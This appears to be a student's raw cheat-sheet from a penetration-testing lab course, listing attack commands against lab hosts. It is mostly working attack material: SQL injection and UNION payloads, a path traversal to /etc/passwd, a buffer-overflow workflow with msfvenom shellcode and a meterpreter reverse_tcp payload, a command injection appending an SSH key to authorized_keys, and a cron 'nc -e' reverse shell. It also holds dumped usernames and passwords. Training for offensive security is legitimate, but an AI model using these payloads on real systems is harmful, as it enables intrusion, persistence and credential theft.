```
lin-ops: RHDU-503-M qYL2uTC1X3qJMlq 10.50.26.45 http://10.50.20.250:8000
greybox: RHDU-503-M qYL2uTC1X3qJMlq 10.50.38.68

ping sweep: for i in {1..254};do (ping -c 1 192.168.28.$i 2>/dev/null | grep "bytes from" &);done

nmap -v -sT -Pn -T4 --script discovery 192.168.28.100

ssh student@10.50.38.68 -L 4444:192.168.28.111:8080



../../../../../../../../../../../etc/passwd



?username=tom' or 1='1&passwd=tom' or 1='1


http://10.50.40.232/uniondemo.php?Selection=3 UNION select table_schema, table_name, table_column FROM information_schema.columns


http://localhost:10034/cases/productsCategory.php?product=7 UNION select username,name,user_id FROM siteusers.users




Boss | 6jr9E3hTQAMpUFKPC19M | admin@website.com
-- | -- | --
Maverick | turn&burn | scientollogy4life@hotmail.com
phreak | pwd | incarcerated@yahoo.com
Susan | flowers99 | susan.boyle@eHarmony.com
TW | imAPlaya | tiger@woods.com
1-2-3-4 | sayULuvM3 | cmnshkyrbdy@baby.org
rich_kid | 1M$ | mark@fb.com
p0pStar | thrilla | MJ@neverland.edu
Joe | vato | smarttest@plnitErth.gov
  | flag: | 87s2V }

bVpsTXlaa0hwcFJoUDFzaFBYQXQK

firstname=Hacker&lastname=Boy&username=Boss3&password=password&email=admin%40website.com&parmission=1&submit=Register

xfreerdp /u:student /v:10.50.26.201 -dynamic-resolution +glyph-cache +clipboard

INSERT INTO members (first_name, last_name, username, password, email, permission) VALUES ('Hacker', 'Boy', 'hacker', 'hacker', 'hacker', 1)




gdp <function>

disass

disass <function>

run

aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa

https://wiremask.eu/tools/buffer-overflow-pattern-generator/

quit

vim lin_buf.py (wiremask string)

gdb func

run <<< $(python demo_attack.py)

put eip value in wiremask, get offset

script: string * 62

quit

env - gdb func

show env

unset env LINES/COLUMNS

show env

run func

aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa

info proc map

find /b <first after heap>, <bottom of stack>, 0xff, 0xe4

quit

script change eip to reverse value

mfsconsole

use payload/linux/x86/exec

show options

set CMD whoami

generate -b "\x00" -f python

copy: buf =  b""
      buf += b"\xdb\xca\xd9\x74\x24\xf4\xbe\x79\x03\xf7\x38\x58"
      buf += b"\x33\xc9\xb1\x0b\x31\x70\x19\x83\xe8\xfc\x03\x70"
      buf += b"\x15\x9b\xf6\x9d\x33\x03\x60\x33\x22\xdb\xbf\xd7"
      buf += b"\x23\xfc\xa8\x38\x47\x6a\x29\x2f\x88\x08\x40\xc1"
      buf += b"\x5f\x2f\xc0\xf5\x67\xaf\xe5\x05\x1f\xc7\x8a\x64"
      buf += b"\xb2\x7e\x55\x30\x1f\x09\xb4\x73\x1f"

add under eip

add + buf in print statement

sudo ./func <<< $(python lin_buf.py)



Windows:

msfvenom -p windows/meterpreter/reverse_tcp lhost=10.50.26.45 lport=4444 -b "\x00" -f python

www-data:x:33:33:www-data:/var/www:/bin/bash

; echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDPQXLFnZxl1JlSgGGtTwUUfMHvsVV20ISA1EZfA04OaX+k5EEifA83bBwsuaM/EkPFvLyi8jL3bmxGnNx/PxR7VXfprON+h3qoqmn9dJbGgwGwXSYmF+XC1Om2lZx2N61gOCtkb7mqq2BHo6b3WUB5yvPlCIWM31TwAzzJzLsW5DpIxUGaKt9o0h4ux/LRbayLQWVISRJp8TZUliKdSGyKe3mi1F9OKu7d7Huhh8suOoF14mdTygWy7iyD2AvHzzOrrmT0P9qNmKiJW7lYHVNkGjc+Jagg0wtLqMVRXiVtOIZ7VNrqCAYWQ1p9mlOXBhb2GYXhQ2OKfVdHaNj5jrvz student@lin-ops" >> /var/www/.ssh/authorized_keys


ghjcnbnenrf

* * * * * nc -e 192.168.28.135 33403 /bin/bash


root:x:0:0:root:/root:/bin/bash daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin bin:x:2:2:bin:/bin:/usr/sbin/nologin sys:x:3:3:sys:/dev:/usr/sbin/nologin sync:x:4:65534:sync:/bin:/bin/sync games:x:5:60:games:/usr/games:/usr/sbin/nologin man:x:6:12:man:/var/cache/man:/usr/sbin/nologin lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin mail:x:8:8:mail:/var/mail:/usr/sbin/nologin news:x:9:9:news:/var/spool/news:/usr/sbin/nologin uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin proxy:x:13:13:proxy:/bin:/usr/sbin/nologin www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin backup:x:34:34:backup:/var/backups:/usr/sbin/nologin list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin systemd-network:x:100:102:systemd Network Management,,,:/run/systemd/netif:/usr/sbin/nologin systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd/resolve:/usr/sbin/nologin syslog:x:102:106::/home/syslog:/usr/sbin/nologin messagebus:x:103:107::/nonexistent:/usr/sbin/nologin _apt:x:104:65534::/nonexistent:/usr/sbin/nologin lxd:x:105:65534::/var/lib/lxd/:/bin/false uuidd:x:106:110::/run/uuidd:/usr/sbin/nologin dnsmasq:x:107:65534:dnsmasq,,,:/var/lib/misc:/usr/sbin/nologin landscape:x:108:112::/var/lib/landscape:/usr/sbin/nologin sshd:x:109:65534::/run/sshd:/usr/sbin/nologin pollinate:x:110:1::/var/cache/pollinate:/bin/false ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash mysql:x:111:115:MySQL Server,,,:/nonexistent:/bin/false user2:x:1001:1001::/home/user2:/bin/sh 


www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin

PublicAffairs@TargetCorp.com

Array ( [0] => user2 [name] => user2 [1] => RntyrfVfNER78 [pass] => RntyrfVfNER78 ) 1Array ( [0] => user3 [name] => user3 [1] => Obo4GURRnccyrf [pass] => Obo4GURRnccyrf ) 1Array ( [0] => Lee_Roth [name] => Lee_Roth [1] => anotherpassword4THEages [pass] => anotherpassword4THEages ) 1



HAM                     | 32 | $15
--                      | -- | --
Aaron                   | 1 | $Aaron
user2                   | 2 | $user2
user3                   | 3 | $user3
Lroth                   | 4 | $Lee_Roth
ncnffjbeqlCn$jbeq       | 1 | $Aaron     apasswordyPa$word
RntyrfVfNER78           | 2 | $user2
Obo4GURRnccyrf          | 3 | $user3
anotherpassword4THEages | 4 | $Lroth



localhost | *BF207353FF1EAA9EBA7DD87E37E6D278746F17CD | $webuser


192.168.28.172
192.168.28.181
192.168.28.190

```